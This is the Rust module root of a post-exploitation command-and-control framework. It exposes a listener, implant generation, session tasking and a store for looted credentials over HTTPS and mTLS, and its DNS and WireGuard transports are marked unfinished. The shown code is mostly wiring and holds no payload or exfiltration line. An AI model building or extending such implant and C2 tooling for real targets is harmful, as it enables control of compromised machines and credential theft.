//! The post-exploitation core: listener, unique-key implant generation, a
//! session model, typed tasking with evidence, and a loot/credentials store,
//! with HTTPS and mTLS transports behind one interface.
//!
//! DNS and WireGuard are recognised transports but report an honest
//! "not implemented" error naming what is missing for a live listener; the
//! DNS codec/framing and WireGuard key-exchange/framing primitives are
//! implemented under `dns` and `wireguard`.

mod certs;
mod config;
pub mod dns;
mod error;
mod implant;
mod keys;
mod listener;
mod loot;
mod profile;
mod protocol;
mod session;
mod state;
mod tls;
mod transport;
pub mod wireguard;

pub use certs::ServerIdentity;
pub use config::ImplantConfig;
pub use error::C2Error;
pub use implant::{generate_implant, run_embedded_implant, Implant};
pub use keys::{generate_implant_key, random_nonce, sign_nonce, verify_nonce, ImplantKey};
pub use listener::{c2_listener_for, C2Listener};
pub use loot::{C2Credential, LootItem, LootStore};
pub use profile::{C2Profile, C2ProfileBuilder, MalleableHttp};
pub use session::{C2Session, C2Task, Evidence, SessionMode, SessionSummary, TaskStatus};
pub use transport::Transport;

use std::sync::Arc;

/// Parse a transport name into a `Transport`.
pub fn transport_from_str(s: &str) -> Result<Transport, C2Error> {
    s.parse()
}

/// Start a C2 listener (the DSL `c2("https", port: 443)`).
pub fn c2_listener(transport: &str, host: &str, port: u16) -> Result<Arc<C2Listener>, C2Error> {
    let transport = transport_from_str(transport)?;
    if !transport.is_supported() {
        return Err(C2Error::NotImplemented {
            feature: transport.as_str().to_string(),
            missing: not_implemented_reason(transport).to_string(),
        });
    }
    C2Listener::bind(transport, host, port)
}

/// Start a listener using an identity produced earlier (e.g. by `generate_implant`).
pub fn c2_listener_with_identity(
    host: &str,
    port: u16,
    identity: &ServerIdentity,
) -> Result<Arc<C2Listener>, C2Error> {
    C2Listener::bind_with_identity(identity.transport, host, port, identity.clone())
}

/// Shorthand: auto-listen and build a unique-key implant in one call. The
/// listener stays alive in the process registry and is reachable via
/// `c2_listener_for(host, port)`.
pub fn implant(
    platform: &str,
    arch: &str,
    transport: &str,
    host: &str,
    port: u16,
) -> Result<Implant, C2Error> {
    let listener = c2_listener(transport, host, port)?;
    listener.implant(platform, arch)
}

fn not_implemented_reason(t: Transport) -> &'static str {
    match t {
        Transport::Dns => {
            "a DNS transport (a DNS listener and a DNS-encoded implant channel are not built)"
        }
        Transport::WireGuard => {
            "a live WireGuard tunnel (a UDP socket, a Noise IKpsk2 handshake, and a TUN interface are not built; X25519 key exchange material and message framing are implemented in wireguard)"
        }
        _ => "a working transport",
    }
}
